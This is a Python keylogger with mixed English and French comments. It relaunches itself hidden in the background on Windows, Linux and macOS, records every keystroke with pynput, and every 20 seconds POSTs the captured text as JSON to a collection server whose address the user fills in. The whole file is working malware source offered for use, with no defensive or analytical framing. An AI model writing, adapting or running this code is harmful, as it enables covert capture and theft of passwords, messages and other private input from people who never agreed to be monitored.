import sys
import subprocess
import os
# Install pynput using the following command: pip install pynput
# Import the mouse and keynboard from pynput
from pynput import keyboard
# We need to import the requests library to Post the data to the server.
import requests
# To transform a Dictionary to a JSON string we need the json package.
import json
#  The Timer module is part of the threading package.
import threading

# We make a global variable text where we'll save a string of the keystrokes which we'll send to the server.
text = ""

# Hard code the values of your server and ip address here.
ip_address = "addresse_ip_du_serveur_de_ecuperation"
port_number = "Numero_du_port_utiliser par le serveur_de recuperation"
# Time interval in seconds for code to execute.
time_interval = 20

def lancer_en_arriere_plan():
    # Vérifie si le script a déjà été relancé en arrière-plan pour éviter une boucle infinie
    if "--background" not in sys.argv:
        if os.name == 'nt':  # Windows
            # Lance une nouvelle instance sans fenêtre de console
            subprocess.Popen(
                [sys.executable] + sys.argv + ["--background"],
                creationflags=subprocess.DETACHED_PROCESS | subprocess.CREATE_NEW_PROCESS_GROUP
            )
        else:  # Linux / macOS
            # Lance une nouvelle session détachée
            subprocess.Popen(
                [sys.executable] + sys.argv + ["--background"],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
                start_new_session=True
            )
        # Quitte le processus d'origine (la console se libère immédiatement)
        sys.exit()

# Appeler cette fonction au tout début du script
lancer_en_arriere_plan()

def send_post_req():
  global text  # On accède à la variable globale
  try:
    # 1. On copie ou isole le texte actuel à envoyer
    current_text = text

    # Si vous voulez envoyer uniquement le nouveau texte et vider le buffer immédiatement :
    # (On remet text à vide pour accumuler la suite)
    text = ""

    # On prépare le payload avec le texte de cette période
    payload = json.dumps({"keyboardData": current_text})

    # Envoi de la requête POST
    r = requests.post(
        f"http://{ip_address}:{port_number}",
        data=payload,
        headers={"Content-Type": "application/json"},
    )

  except:
    print("Couldn't complete request!")
    # Optionnel : si l'envoi échoue, vous pouvez remettrent le texte dans 'text' pour ne pas le perdre
    # text = current_text + text

  # On relance le timer pour le prochain intervalle
  timer = threading.Timer(time_interval, send_post_req)
  timer.start()
# We only need to log the key once it is released. That way it takes the modifier keys into consideration.
def on_press(key):
    global text

# Based on the key press we handle the way the key gets logged to the in memory string.
# Read more on the different keys that can be logged here:
# https://pynput.readthedocs.io/en/latest/keyboard.html#monitoring-the-keyboard
    if key == keyboard.Key.enter:
        text += "\n"
    elif key == keyboard.Key.tab:
        text += "\t"
    elif key == keyboard.Key.space:
        text += " "
    elif key == keyboard.Key.shift:
        pass
    elif key == keyboard.Key.backspace and len(text) == 0:
        pass
    elif key == keyboard.Key.backspace and len(text) > 0:
        text = text[:-1]
    elif key == keyboard.Key.ctrl_l or key == keyboard.Key.ctrl_r:
        pass
    elif key == keyboard.Key.esc:
        return False
    else:
        # We do an explicit conversion from the key object to a string and then append that to the string held in memory.
        text += str(key).strip("'")

# A keyboard listener is a threading.Thread, and a callback on_press will be invoked from this thread.
# In the on_press function we specified how to deal with the different inputs received by the listener.
with keyboard.Listener(
    on_press=on_press) as listener:
    # We start of by sending the post request to our server.
    send_post_req()
    listener.join()
